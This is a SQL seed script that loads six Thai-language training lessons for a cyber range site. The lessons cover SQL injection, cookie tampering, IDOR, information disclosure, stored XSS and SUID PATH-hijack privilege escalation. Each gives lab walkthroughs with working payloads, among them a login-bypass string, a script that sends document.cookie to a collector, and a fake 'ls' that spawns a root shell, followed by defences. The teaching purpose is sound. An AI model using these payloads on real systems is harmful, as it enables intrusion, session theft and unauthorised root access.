-- ============================================================
-- seed_lessons_rich.sql - เนื้อหา Learning Path เชิงลึก 6 ช่องโหว่
-- วางทั้งก้อนใน phpMyAdmin > SQL > Go (รันซ้ำได้ ทับของเดิมตาม slug)
-- ต้องมีตาราง lessons อยู่แล้ว (schema.sql / migrate_admin.sql)
-- ============================================================
USE cyber_range;

INSERT INTO lessons (slug, title, category, difficulty, body, challenge_id, sort_order) VALUES
  ('sqli', 'SQL Injection — หลอกฐานข้อมูลให้เปิดประตู', 'SQL Injection', 'ง่าย', '<p>เว็บไซต์เกือบทุกที่มี <strong>ฐานข้อมูล (database)</strong> ทำงานอยู่เบื้องหลัง เก็บข้อมูลผู้ใช้ สินค้า คำสั่งซื้อ ฯลฯ เวลาเรากรอกฟอร์ม (เช่น login) เว็บจะเอาสิ่งที่เราพิมพ์ไป "ประกอบเป็นประโยคคำสั่ง SQL" แล้วส่งให้ฐานข้อมูลตอบ</p>
<p><strong>SQL Injection</strong> คือการแอบเติม "คำสั่งพิเศษ" ลงในช่องกรอก เพื่อเปลี่ยนความหมายของประโยค SQL นั้น — เปรียบเหมือนเขียนต่อท้ายใบคำขอเข้าตึกว่า "...หรือใครก็ได้" แล้ว รปภ. อ่านรวดเดียวจบเลยปล่อยผ่าน</p>

<h2>ช่องโหว่นี้เกิดขึ้นได้ยังไง</h2>
<p>ต้นเหตุคือเว็บเอา input ของเรา <strong>ไปต่อเป็นข้อความ SQL ตรงๆ</strong> โดยไม่แยกว่าอันไหนคือ "ข้อมูล" อันไหนคือ "คำสั่ง" ลองดูโค้ดฝั่งเซิร์ฟเวอร์ที่เขียนผิด:</p>
<pre><code>query = "SELECT * FROM users WHERE username = ''" + username + "'' AND password = ''" + password + "''"</code></pre>
<p>ถ้าเราพิมพ์ username เป็นข้อความธรรมดาก็ไม่มีอะไร แต่ถ้าเราแอบใส่เครื่องหมายฟันหนู (<code>''</code>) เข้าไป เราจะ "ปิดข้อความ" ของเว็บแล้วเขียนคำสั่งของเราต่อได้</p>

<h2>ทำงานอย่างไร (ทีละขั้น)</h2>
<ol>
<li>เว็บรับ input จากฟอร์ม / URL / cookie แล้วเอาไปต่อเป็นข้อความ SQL</li>
<li>เพราะไม่แยกข้อมูลกับคำสั่ง เราจึงแทรกตัวที่ทำให้ "ความหมายของ SQL เปลี่ยน" เข้าไปได้</li>
<li>ผลลัพธ์ขึ้นกับสิทธิ์ของบัญชีที่เว็บใช้ต่อฐานข้อมูล — เบาสุดคือ login ผ่านโดยไม่รู้รหัส หนักสุดคือดึง/ลบข้อมูลทั้งตารางได้</li>
</ol>

<h2>ชนิดที่พบบ่อย</h2>
<h3>1. Authentication Bypass (ข้ามการ login)</h3>
<p>ทำให้เงื่อนไขตรวจรหัสผ่านเป็นจริงเสมอ หรือตัดทิ้งด้วย comment ของ SQL (<code>--</code>)</p>
<pre><code>Username:  admin'' --
Password:  (อะไรก็ได้)</code></pre>
<p>ประโยคที่เว็บสร้างจะกลายเป็น <code>... WHERE username = ''admin'' --'' AND password = ''...''</code> ส่วนหลัง <code>--</code> ถูกมองเป็นคอมเมนต์ เหลือแค่เช็ก username = admin เท่านั้น</p>

<h3>2. UNION-based (ผนวกคิวรีเพื่อดึงข้อมูลตารางอื่น)</h3>
<pre><code>'' UNION SELECT username, password FROM admin_users -- </code></pre>
<p>ใช้ <code>UNION</code> ต่อผลคิวรีของเราเข้ากับของเดิม ดึงข้อมูลจากตารางที่ไม่ควรเห็นออกมาแสดงปนกัน</p>

<h3>3. Blind SQLi (มองผลไม่เห็นตรงๆ)</h3>
<p>บางเว็บไม่โชว์ผลหรือ error เราเลยถามแบบ "จริง/เท็จ" แล้วดูว่าหน้าเปลี่ยนไหม (Boolean-based) หรือแทรกฟังก์ชันหน่วงเวลาแล้ววัดว่าตอบช้าลงไหม (Time-based)</p>
<pre><code>'' AND IF(1=1, SLEEP(5), 0) -- </code></pre>

<h2>ลงมือในด่านนี้ — Login Bypass คลาสสิก</h2>
<p>ด่าน <code>sqli-login</code> มีฟอร์ม login ที่เอา input ไปต่อ SQL ตรงๆ รหัสแอดมินตั้งใจทำให้เดายาก เพื่อบังคับให้เราใช้ SQLi จริงๆ</p>
<ol>
<li>ที่ช่อง Username ลองพิมพ์ <code>''</code> ตัวเดียวแล้วกด Login — ถ้าขึ้น error แปลกๆ แปลว่ามีช่องโหว่</li>
<li>พิมพ์ payload ข้าม login: ช่อง <strong>Username</strong> ใส่ <code>admin'' -- </code> (เว้นวรรค 1 เคาะหลัง <code>--</code>)</li>
<li>ช่อง <strong>Password</strong> ปล่อยว่าง แล้วกด Login — จะเข้าเป็น admin และเห็น flag</li>
</ol>
<blockquote>เคล็ดลับ: ถ้า <code>admin'' -- </code> ไม่เวิร์ก ลองอีกแบบที่ช่อง Password ใส่ <code>'' OR ''1''=''1</code> (ปิดฟันหนูให้ครบคู่)</blockquote>

<h2>แนวทางป้องกัน</h2>
<ol>
<li><strong>Parameterized Query / Prepared Statement</strong> — วิธีที่ดีที่สุด แยกคำสั่งกับข้อมูลคนละช่อง ฐานข้อมูลจะมอง input เป็น "ข้อความ" เสมอ ไม่ใช่คำสั่ง</li>
<li><strong>Stored Procedure</strong> — เก็บโครงคำสั่งไว้ล่วงหน้า ส่งเข้าแค่พารามิเตอร์</li>
<li><strong>Validate / Sanitize input</strong> — ตรวจชนิด ความยาว รูปแบบ (ใช้เสริม ไม่ใช่ด่านเดียว)</li>
<li><strong>Least Privilege</strong> — บัญชีที่เว็บใช้ต่อ DB ให้สิทธิ์เท่าที่จำเป็น อย่าใช้ root</li>
</ol>
<pre><code># ตัวอย่างที่ปลอดภัย (Python)
cur.execute("SELECT * FROM users WHERE username=%s AND password=%s", (username, pw_hash))</code></pre>', 'sqli-login', 1)
ON DUPLICATE KEY UPDATE
  title=VALUES(title), category=VALUES(category), difficulty=VALUES(difficulty),
  body=VALUES(body), challenge_id=VALUES(challenge_id), sort_order=VALUES(sort_order);

INSERT INTO lessons (slug, title, category, difficulty, body, challenge_id, sort_order) VALUES
  ('broken-access', 'Broken Access Control — แอบเป็นแอดมินด้วยคุกกี้', 'Broken Access Control', 'ง่าย', '<p><strong>Access Control (การควบคุมสิทธิ์)</strong> คือกฎที่บอกว่า "ใครทำอะไรได้บ้าง" เช่น ผู้ใช้ทั่วไปดูได้แค่ข้อมูลตัวเอง ส่วนแอดมินเข้าหน้าจัดการระบบได้ <strong>Broken Access Control</strong> คือเมื่อกฎนี้ถูกบังคับใช้ผิดที่ ทำให้ผู้ใช้ธรรมดา "ยกระดับ" ตัวเองเป็นแอดมินได้</p>
<p>เปรียบเหมือนบัตรพนักงานที่เขียนตำแหน่งไว้ด้วยดินสอ แล้วให้พนักงานถือเอง — ใครก็ลบแล้วเขียนว่า "ผู้จัดการ" เองได้</p>

<h2>ช่องโหว่นี้เกิดขึ้นได้ยังไง</h2>
<p>เว็บนี้เก็บ "สิทธิ์" ของผู้ใช้ไว้ใน <strong>cookie ฝั่ง client</strong> เช่น <code>role=guest</code> แล้วเชื่อค่านี้ตรงๆ ตอนตัดสินใจว่าจะให้เข้าหน้าแอดมินไหม — ปัญหาคือ cookie อยู่ในเครื่องผู้ใช้ <strong>เราแก้เองได้</strong></p>
<pre><code># โค้ดที่เขียนผิด: เชื่อ role จาก cookie ที่ client ควบคุมได้
role = request.cookies.get("role", "guest")
if role == "admin":
    show_flag()</code></pre>

<h2>ทำงานอย่างไร (ทีละขั้น)</h2>
<ol>
<li>ผู้ใช้ล็อกอินได้สิทธิ์ต่ำ ระบบตั้ง cookie เช่น <code>role=guest</code></li>
<li>ทุกครั้งที่เข้าหน้าแอดมิน เว็บอ่าน cookie ตัวนี้เพื่อเช็กสิทธิ์</li>
<li>ผู้โจมตีแก้ค่า cookie เป็น <code>admin</code> เอง เว็บเชื่อทันทีเพราะไม่มีการยืนยันฝั่งเซิร์ฟเวอร์</li>
</ol>

<h2>ชนิดที่พบบ่อย</h2>
<h3>1. ความเชื่อใจค่าจาก client</h3>
<p>เก็บสิทธิ์ไว้ใน cookie / hidden field / URL parameter ที่ผู้ใช้แก้ได้ (เช่น <code>isAdmin=false</code>, <code>role=user</code>)</p>
<h3>2. Forced Browsing</h3>
<p>เดา URL ของหน้าที่ควรถูกจำกัด เช่น <code>/admin</code>, <code>/panel</code> แล้วเข้าได้เลยเพราะหน้านั้นไม่เช็กสิทธิ์ซ้ำ</p>

<h2>ลงมือในด่านนี้ — แอบเป็นแอดมินด้วยคุกกี้</h2>
<p>ด่าน <code>cookie-admin</code> ให้เราเป็น <code>guest</code> และกั้นหน้า <code>/panel</code> ไว้ เป้าหมายคือแก้ cookie เป็น admin</p>
<ol>
<li>เปิดเว็บด่าน แล้วเปิด DevTools (กด F12) ไปที่แท็บ <strong>Application → Cookies</strong></li>
<li>หา cookie ชื่อ <code>role</code> ที่มีค่า <code>guest</code></li>
<li>ดับเบิลคลิกแก้ค่าเป็น <code>admin</code></li>
<li>เข้าหน้า <code>/panel</code> อีกครั้ง (หรือ refresh) — flag จะโผล่</li>
</ol>
<blockquote>ไม่มี DevTools ก็แก้ได้ผ่าน console: <code>document.cookie = "role=admin"</code> แล้ว refresh</blockquote>

<h2>แนวทางป้องกัน</h2>
<ol>
<li><strong>ตัดสินสิทธิ์ที่ฝั่งเซิร์ฟเวอร์เสมอ</strong> — อย่าเชื่อค่าจาก cookie/URL ที่ผู้ใช้แก้ได้</li>
<li><strong>ใช้ session ที่เซ็นลายเซ็น (signed session)</strong> หรือ JWT — ถ้าผู้ใช้แก้ค่า ลายเซ็นจะไม่ตรงและถูกปฏิเสธ</li>
<li><strong>Deny by default</strong> — ปิดทุกอย่างไว้ก่อน แล้วเปิดเฉพาะสิทธิ์ที่อนุญาตอย่างชัดเจน</li>
<li><strong>เช็กสิทธิ์ทุกหน้า/ทุก endpoint</strong> ไม่ใช่แค่ซ่อนปุ่มในหน้า UI</li>
</ol>', 'cookie-admin', 2)
ON DUPLICATE KEY UPDATE
  title=VALUES(title), category=VALUES(category), difficulty=VALUES(difficulty),
  body=VALUES(body), challenge_id=VALUES(challenge_id), sort_order=VALUES(sort_order);

INSERT INTO lessons (slug, title, category, difficulty, body, challenge_id, sort_order) VALUES
  ('idor', 'IDOR — เปลี่ยนเลขใน URL แอบดูข้อมูลคนอื่น', 'IDOR', 'ง่าย', '<p><strong>IDOR (Insecure Direct Object Reference)</strong> คือช่องโหว่ที่เว็บให้เราเข้าถึงข้อมูลผ่าน "ตัวอ้างอิง" ตรงๆ เช่นเลข ID ใน URL (<code>/invoice/1004</code>) แต่ <strong>ลืมเช็ก</strong> ว่าข้อมูลชิ้นนั้นเป็นของเราจริงไหม พอเราลองเปลี่ยนเลข ก็เห็นข้อมูลของคนอื่นได้เลย</p>
<p>เปรียบเหมือนตู้ล็อกเกอร์ที่กุญแจดอกเดียวเปิดได้ทุกตู้ แค่เปลี่ยนหมายเลขหน้าตู้</p>

<h2>ช่องโหว่นี้เกิดขึ้นได้ยังไง</h2>
<p>เว็บเชื่อว่า "ถ้า URL ส่งเลขนี้มา แปลว่าคนนี้มีสิทธิ์ดู" โดยไม่ตรวจว่าเลขนั้นเป็นของคนที่ล็อกอินอยู่จริงหรือเปล่า</p>
<pre><code># โค้ดที่เขียนผิด: ดึงข้อมูลตามเลขที่ส่งมา ไม่เช็กเจ้าของ
invoice = db.get_invoice(request_id)   # <- ขาดการเช็กว่า invoice.owner == current_user
return render(invoice)</code></pre>

<h2>ทำงานอย่างไร (ทีละขั้น)</h2>
<ol>
<li>สังเกตว่ามี "ตัวอ้างอิง" ที่เดาได้ใน URL/ฟอร์ม เช่น เลข ID เรียงกัน</li>
<li>เปลี่ยนตัวอ้างอิงนั้นเป็นค่าอื่น (ของผู้ใช้คนอื่น)</li>
<li>ถ้าเว็บแสดงข้อมูลที่ไม่ใช่ของเราให้เห็น = มีช่องโหว่ IDOR</li>
</ol>

<h2>จุดที่มักเจอ IDOR</h2>
<ul>
<li>เลขในพาธ: <code>/user/1003</code>, <code>/order/58</code></li>
<li>พารามิเตอร์ใน query: <code>?id=1003</code>, <code>?file=report_12.pdf</code></li>
<li>ค่าใน body ของ API ที่ชี้ไปยัง object ของคนอื่น</li>
</ul>

<h2>ลงมือในด่านนี้ — ใบแจ้งหนี้ของคนอื่น</h2>
<p>ด่าน <code>idor-files</code> ให้เราดูใบแจ้งหนี้ของตัวเอง (id <code>1004</code>) แต่ใบของ admin (id <code>1</code>) มี flag ซ่อนอยู่ในโน้ตลับ</p>
<ol>
<li>เปิดหน้าใบแจ้งหนี้ของเรา สังเกตเลข id ใน URL (เช่น <code>1004</code>)</li>
<li>ลองเปลี่ยนเลขให้ต่ำลง — ใส่ <code>?id=1</code> (หรือเปิดใบ id = 1 ของ admin)</li>
<li>จะเห็น "โน้ตลับ" ที่มี flag อยู่</li>
</ol>
<pre><code>/invoice/1004   ──►   เปลี่ยนเป็น   ──►   /invoice/1</code></pre>

<h2>แนวทางป้องกัน</h2>
<ol>
<li><strong>เช็กความเป็นเจ้าของทุกครั้ง</strong> — ก่อนแสดงข้อมูล ต้องยืนยันว่า object นี้เป็นของผู้ใช้ที่ล็อกอินอยู่</li>
<li><strong>อย่าเชื่อ ID จาก client</strong> — ดึง "ของฉัน" จาก session ไม่ใช่จากเลขที่ผู้ใช้ส่งมา</li>
<li><strong>ใช้ตัวอ้างอิงที่เดายาก</strong> เช่น UUID แทนเลขเรียง (ช่วยลดความง่าย แต่ไม่ทดแทนการเช็กสิทธิ์)</li>
</ol>', 'idor-files', 3)
ON DUPLICATE KEY UPDATE
  title=VALUES(title), category=VALUES(category), difficulty=VALUES(difficulty),
  body=VALUES(body), challenge_id=VALUES(challenge_id), sort_order=VALUES(sort_order);

INSERT INTO lessons (slug, title, category, difficulty, body, challenge_id, sort_order) VALUES
  ('info-disclosure', 'Information Disclosure — ความลับที่ลืมทิ้งไว้', 'Information Disclosure', 'ง่าย', '<p><strong>Information Disclosure</strong> คือการที่เว็บ "เผลอเปิดเผย" ข้อมูลที่ไม่ควรให้คนนอกเห็น เช่น รหัสผ่าน คีย์ลับ โครงสร้างระบบ หรือไฟล์สำรอง — บ่อยครั้งไม่ใช่การเจาะอะไรซับซ้อน แค่ "ไปดูในที่ที่เจ้าของลืมปิด"</p>
<p>เปรียบเหมือนร้านที่ล็อกประตูหน้าอย่างดี แต่แปะกระดาษรหัสตู้เซฟไว้หลังเคาน์เตอร์ที่มองเห็นได้</p>

<h2>ช่องโหว่นี้เกิดขึ้นได้ยังไง</h2>
<p>มักเกิดจากความเลินเล่อของผู้พัฒนา เช่น ลืมลบไฟล์สำรอง เขียนคีย์ลับไว้ในคอมเมนต์ หรือเปิด error แบบละเอียดบนเซิร์ฟเวอร์จริง</p>

<h2>แหล่งที่มักรั่ว</h2>
<h3>1. ซอร์สโค้ดของหน้าเว็บ (View Source)</h3>
<p>กด <code>Ctrl+U</code> ดู HTML ดิบ บางทีมีคอมเมนต์ที่เผยคีย์ลับ หรือ path ของไฟล์ภายใน</p>
<pre><code>&lt;!-- หมายเหตุทีมงาน: ไฟล์สำรองอยู่ที่ /backup.txt อย่าลืมลบ! --&gt;</code></pre>
<h3>2. ไฟล์มาตรฐาน / ไฟล์สำรอง</h3>
<p><code>/robots.txt</code> มักบอก path ที่ "ไม่อยากให้ค้นเจอ" (กลายเป็นชี้โพรงเอง), ไฟล์ <code>.bak</code>, <code>backup.txt</code>, <code>.git/</code> ที่ลืมลบ</p>
<h3>3. ข้อความ Error ที่ละเอียดเกินไป</h3>
<p>Error ที่โชว์ stack trace, เวอร์ชันซอฟต์แวร์ หรือโครงสร้างฐานข้อมูล = เบาะแสให้ผู้โจมตีขั้นต่อไป</p>

<h2>ลงมือในด่านนี้ — ความลับในซอร์สโค้ด</h2>
<p>ด่าน <code>source-secret</code> ซ่อน flag ไว้ในไฟล์สำรองที่ลืมลบ มีเบาะแสทิ้งไว้ในหน้าเว็บและ robots.txt</p>
<ol>
<li>เปิดเว็บด่าน กด <code>Ctrl+U</code> ดู View Source — จะเจอคอมเมนต์ HTML บอกที่อยู่ไฟล์สำรอง</li>
<li>ลองเปิด <code>/robots.txt</code> — จะเห็นบรรทัด <code>Disallow: /backup.txt</code> (ชี้เป้าให้เอง)</li>
<li>เปิด <code>/backup.txt</code> ตรงๆ — flag อยู่ในบรรทัด <code>recovery_key</code></li>
</ol>

<h2>แนวทางป้องกัน</h2>
<ol>
<li><strong>อย่าเก็บความลับไว้ในซอร์ส/คอมเมนต์</strong> — ใช้ไฟล์ตั้งค่าแยกที่เข้าถึงจากภายนอกไม่ได้ หรือ secret manager</li>
<li><strong>ลบไฟล์สำรอง/ไฟล์ทดสอบ</strong> ก่อนขึ้นระบบจริง และห้ามเสิร์ฟ <code>.git/</code>, <code>.bak</code></li>
<li><strong>ปิด error แบบละเอียดบน production</strong> — โชว์ข้อความกลางๆ ให้ผู้ใช้ ส่วนรายละเอียดเก็บใน log ภายใน</li>
<li><strong>robots.txt ไม่ใช่การรักษาความปลอดภัย</strong> — อะไรที่ต้องลับ ต้องกั้นด้วยสิทธิ์จริง ไม่ใช่แค่ขอร้องไม่ให้ค้น</li>
</ol>', 'source-secret', 4)
ON DUPLICATE KEY UPDATE
  title=VALUES(title), category=VALUES(category), difficulty=VALUES(difficulty),
  body=VALUES(body), challenge_id=VALUES(challenge_id), sort_order=VALUES(sort_order);

INSERT INTO lessons (slug, title, category, difficulty, body, challenge_id, sort_order) VALUES
  ('xss', 'Stored XSS — ฝังสคริปต์ดักเหยื่อในหน้าเว็บ', 'XSS', 'ปานกลาง', '<p><strong>XSS (Cross-Site Scripting)</strong> คือการฝัง "สคริปต์" (โค้ด JavaScript) ลงในเว็บ เพื่อให้มันทำงานในเบราว์เซอร์ของ <strong>คนอื่น</strong> ที่เปิดหน้านั้น แบบ <strong>Stored XSS</strong> คือสคริปต์ถูกเก็บไว้ในเซิร์ฟเวอร์ (เช่นในช่องคอมเมนต์) แล้วเด้งใส่ทุกคนที่เข้ามาดู</p>
<p>เปรียบเหมือนแปะกับดักไว้บนบอร์ดประกาศสาธารณะ ใครเดินมาอ่านก็โดนหมด</p>

<h2>ช่องโหว่นี้เกิดขึ้นได้ยังไง</h2>
<p>เว็บเอาข้อความที่ผู้ใช้พิมพ์มา "แสดงตรงๆ" โดยไม่ <strong>escape</strong> เครื่องหมาย <code>&lt;</code> <code>&gt;</code> ก่อน เบราว์เซอร์เลยเข้าใจผิดว่าข้อความของเราเป็นโค้ดที่ต้องรันจริง</p>
<pre><code># โค้ดที่เขียนผิด: เอา comment ของผู้ใช้ไป render โดยไม่ escape
return render_template_string("&lt;div&gt;" + comment + "&lt;/div&gt;")</code></pre>

<h2>ทำงานอย่างไร (ทีละขั้น)</h2>
<ol>
<li>ผู้โจมตีโพสต์ข้อความที่มี <code>&lt;script&gt;</code> ลงในช่องที่คนอื่นจะเห็น</li>
<li>เซิร์ฟเวอร์เก็บข้อความนั้นไว้ (stored)</li>
<li>เมื่อเหยื่อ (เช่นแอดมิน) เปิดหน้านั้น สคริปต์รันในเบราว์เซอร์ของเหยื่อด้วยสิทธิ์ของเหยื่อ</li>
<li>สคริปต์ขโมย cookie/session แล้วส่งไปให้ผู้โจมตี</li>
</ol>

<h2>ชนิดของ XSS</h2>
<ul>
<li><strong>Stored</strong> — สคริปต์ถูกเก็บถาวร เด้งใส่ทุกคนที่เข้าดู (อันตรายสุด)</li>
<li><strong>Reflected</strong> — สคริปต์อยู่ใน URL เด้งกลับเฉพาะคนที่กดลิงก์นั้น</li>
<li><strong>DOM-based</strong> — เกิดจาก JavaScript ฝั่ง client เอาค่าที่ควบคุมได้ไปใส่หน้าเว็บโดยตรง</li>
</ul>

<h2>ลงมือในด่านนี้ — เว็บบอร์ด Stored XSS</h2>
<p>ด่าน <code>stored-xss</code> มีช่องคอมเมนต์ที่ไม่ sanitize และมี "admin bot" แวะเข้ามาดูบอร์ดทุกๆ ~8 วินาที พร้อม cookie ลับที่มี flag</p>
<ol>
<li>ทดสอบก่อนว่าช่องโหว่ทำงาน: โพสต์คอมเมนต์ <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> ถ้ามีกล่องเด้ง = ใช้ได้</li>
<li>เปลี่ยนเป็น payload ขโมย cookie แล้วยิงไปที่ตัวเก็บของผู้โจมตี (<code>/steal</code>):</li>
</ol>
<pre><code>&lt;script&gt;new Image().src=''/steal?c=''+document.cookie&lt;/script&gt;</code></pre>
<ol>
<li>รอสักครู่ให้ admin bot แวะมาโดนกับดัก</li>
<li>เปิดดูกล่อง <strong>STOLEN</strong> ด้านล่างของหน้า — cookie ของ bot (ซึ่งมี flag) จะถูกส่งมาที่นั่น</li>
</ol>

<h2>แนวทางป้องกัน</h2>
<ol>
<li><strong>Escape output เสมอ</strong> — ก่อนแสดงข้อความของผู้ใช้ แปลง <code>&lt;</code> เป็น <code>&amp;lt;</code> เบราว์เซอร์จะมองเป็นข้อความธรรมดา</li>
<li><strong>ใช้ระบบ template ที่ auto-escape</strong> (เช่น Jinja2 โหมดปกติ) อย่าใช้ <code>| safe</code> กับ input ผู้ใช้</li>
<li><strong>Content Security Policy (CSP)</strong> — จำกัดว่าสคริปต์รันจากที่ไหนได้บ้าง</li>
<li><strong>ตั้ง cookie เป็น HttpOnly</strong> — JavaScript อ่าน cookie ไม่ได้ ลดผลของการขโมย session</li>
</ol>', 'stored-xss', 5)
ON DUPLICATE KEY UPDATE
  title=VALUES(title), category=VALUES(category), difficulty=VALUES(difficulty),
  body=VALUES(body), challenge_id=VALUES(challenge_id), sort_order=VALUES(sort_order);

INSERT INTO lessons (slug, title, category, difficulty, body, challenge_id, sort_order) VALUES
  ('privesc', 'Privilege Escalation — จากผู้ใช้ธรรมดาสู่ root', 'OS / Linux', 'ปานกลาง', '<p>ในระบบ Linux มี "ผู้ใช้ธรรมดา" กับ <strong>root</strong> (แอดมินสูงสุด ทำได้ทุกอย่าง) ปกติเราเจาะเข้ามาได้แค่สิทธิ์ต่ำ <strong>Privilege Escalation</strong> คือการหาวิธียกระดับตัวเองจากผู้ใช้ธรรมดาให้เป็น root</p>
<p>เปรียบเหมือนเข้าตึกมาด้วยบัตรพนักงานธรรมดา แล้วหาวิธีได้บัตรผู้จัดการที่เปิดได้ทุกห้อง</p>

<h2>ช่องโหว่นี้เกิดขึ้นได้ยังไง</h2>
<p>บางโปรแกรมถูกตั้ง <strong>SUID bit</strong> ให้ "รันด้วยสิทธิ์เจ้าของ (เช่น root) เสมอ" แม้ผู้ใช้ธรรมดาจะเป็นคนสั่ง ถ้าโปรแกรมนั้นเผลอไปเรียกคำสั่งอื่น <strong>แบบไม่ระบุ path เต็ม</strong> เราก็หลอกให้มันรันคำสั่งของเราด้วยสิทธิ์ root ได้ (เรียกว่า PATH hijacking)</p>
<pre><code># โปรแกรม SUID จะเห็น permission เป็น -rwsr-xr-x (ตัว s คือ SUID)
$ ls -la /usr/local/bin/sysinfo
-rwsr-xr-x 1 root root ... sysinfo</code></pre>

<h2>ทำงานอย่างไร (ทีละขั้น)</h2>
<ol>
<li>ส่องหาโปรแกรม SUID ในระบบ</li>
<li>ดูว่าโปรแกรมนั้นเรียกคำสั่งอื่น (เช่น <code>ls</code>) แบบไม่ใส่ path เต็มไหม</li>
<li>สร้างคำสั่งปลอมชื่อเดียวกัน แล้วแก้ตัวแปร <code>PATH</code> ให้ระบบวิ่งมาเจอของเราก่อน</li>
<li>เมื่อโปรแกรม SUID เรียกคำสั่งนั้น มันจะรัน "ของปลอม" ของเราด้วยสิทธิ์ root</li>
</ol>

<h2>คำสั่งที่ใช้สำรวจบ่อย</h2>
<pre><code># หาไฟล์ SUID ทั้งเครื่อง
find / -perm -4000 2>/dev/null

# ดูว่า binary เรียกคำสั่งอะไรแบบ relative (ชื่อล้วนๆ)
strings /usr/local/bin/sysinfo</code></pre>

<h2>ลงมือในด่านนี้ — SUID Privilege Escalation</h2>
<p>ด่าน <code>suid-privesc</code> เข้าผ่าน SSH (user <code>player</code> / รหัส <code>player123</code>) มีโปรแกรม <code>/usr/local/bin/sysinfo</code> ที่ตั้ง SUID root และเรียก <code>ls</code> แบบไม่ใส่ path เต็ม เป้าหมายคืออ่าน <code>/root/flag.txt</code></p>
<pre><code>mkdir -p /tmp/evil
echo ''#!/bin/bash'' > /tmp/evil/ls
echo ''/bin/bash -p'' >> /tmp/evil/ls   # -p = รักษาสิทธิ์ root ไว้
chmod +x /tmp/evil/ls
export PATH=/tmp/evil:$PATH            # วาง /tmp/evil ไว้หน้า PATH
/usr/local/bin/sysinfo                 # มันจะเรียก ls ปลอมของเรา = ได้ root shell
# พอได้ root แล้ว:
cat /root/flag.txt</code></pre>
<blockquote>ลองพิมพ์ <code>id</code> หลังได้ shell ใหม่ ถ้าเห็น <code>uid=0(root)</code> แปลว่ายกระดับสำเร็จ</blockquote>

<h2>แนวทางป้องกัน</h2>
<ol>
<li><strong>ระบุ path เต็มเสมอ</strong> ในโปรแกรม เช่น <code>/bin/ls</code> แทน <code>ls</code> เพื่อตัดช่อง PATH hijacking</li>
<li><strong>อย่าตั้ง SUID พร่ำเพรื่อ</strong> — ให้เท่าที่จำเป็น และ drop สิทธิ์ทันทีที่ไม่ต้องใช้</li>
<li><strong>ล้างตัวแปรแวดล้อม</strong> (เช่นใช้ <code>secure_getenv</code> / ตั้ง PATH เองในโปรแกรม) ไม่เชื่อ PATH จากผู้ใช้</li>
<li><strong>ตรวจระบบเป็นระยะ</strong> ด้วย <code>find / -perm -4000</code> ว่ามี SUID แปลกปลอมไหม</li>
</ol>', 'suid-privesc', 6)
ON DUPLICATE KEY UPDATE
  title=VALUES(title), category=VALUES(category), difficulty=VALUES(difficulty),
  body=VALUES(body), challenge_id=VALUES(challenge_id), sort_order=VALUES(sort_order);
